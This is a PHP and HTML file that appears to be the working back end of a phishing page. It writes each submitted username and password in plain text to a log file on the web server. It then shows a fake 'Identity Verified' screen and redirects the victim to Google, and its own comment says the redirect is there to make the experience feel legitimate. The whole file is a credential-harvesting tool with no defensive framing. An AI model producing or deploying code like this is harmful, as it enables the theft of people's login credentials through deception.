<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = htmlspecialchars($_POST['username']);
    $password = htmlspecialchars($_POST['password']);

    // LOGGING LOGIC
    $logFile = '/var/www/html/creds.log';
    $logEntry = date('Y-m-d H:i:s') . " - User: $username | Pass: $password\n";
    file_put_contents($logFile, $logEntry, FILE_APPEND);
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verification Successful</title>
    <style>
        body {
            background-color: #0b0e14;
            color: #ffffff;
            font-family: 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            overflow: hidden;
        }

        .success-container {
            text-align: center;
            animation: fadeIn 0.8s ease-out;
        }

        /* The Animated Checkmark */
        .checkmark-circle {
            width: 80px;
            height: 80px;
            position: relative;
            display: inline-block;
            vertical-align: top;
            border: 3px solid #00ff88;
            border-radius: 50%;
            margin-bottom: 20px;
            box-shadow: 0 0 20px rgba(0, 255, 136, 0.2);
        }

        .checkmark {
            border-radius: 5px;
        }

        .checkmark:after {
            content: "";
            position: absolute;
            left: 28px;
            top: 45px;
            width: 15px;
            height: 35px;
            border: solid #00ff88;
            border-width: 0 4px 4px 0;
            transform: rotate(45deg) translate(-50%, -50%);
            transform-origin: center;
            animation: checkmark 0.5s ease-out forwards;
            opacity: 0;
        }

        h1 {
            font-size: 24px;
            font-weight: 300;
            letter-spacing: 1px;
            margin: 10px 0;
        }

        p {
            color: #8892b0;
            font-size: 14px;
        }

        /* Loading Bar */
        .progress-bar {
            width: 200px;
            height: 2px;
            background: #1c222d;
            margin: 20px auto;
            position: relative;
            overflow: hidden;
        }

        .progress-fill {
            width: 100%;
            height: 100%;
            background: #007BFF;
            animation: progress 2s ease-in-out forwards;
            transform-origin: left;
        }

        @keyframes checkmark {
            0% { height: 0; width: 0; opacity: 1; }
            20% { height: 0; width: 15px; opacity: 1; }
            40% { height: 35px; width: 15px; opacity: 1; }
            100% { height: 35px; width: 15px; opacity: 1; }
        }

        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(10px); }
            to { opacity: 1; transform: translateY(0); }
        }

        @keyframes progress {
            0% { transform: scaleX(0); }
            100% { transform: scaleX(1); }
        }
    </style>
</head>
<body>

    <div class="success-container">
        <div class="checkmark-circle">
            <div class="checkmark"></div>
        </div>
        <h1>Identity Verified</h1>
        <div class="progress-bar"><div class="progress-fill"></div></div>
        <p>Thank you, <strong><?php echo $username; ?></strong>.</p>
        <p>Your secure session is being initialized...</p>
    </div>

    <script>
        // Redirect the user to a real site after 15 seconds 
        // to make the experience feel legitimate.
        setTimeout(function() {
            window.location.href = "https://www.google.com";
        }, 15000);
    </script>
</body>
</html>

<?php
}
?>
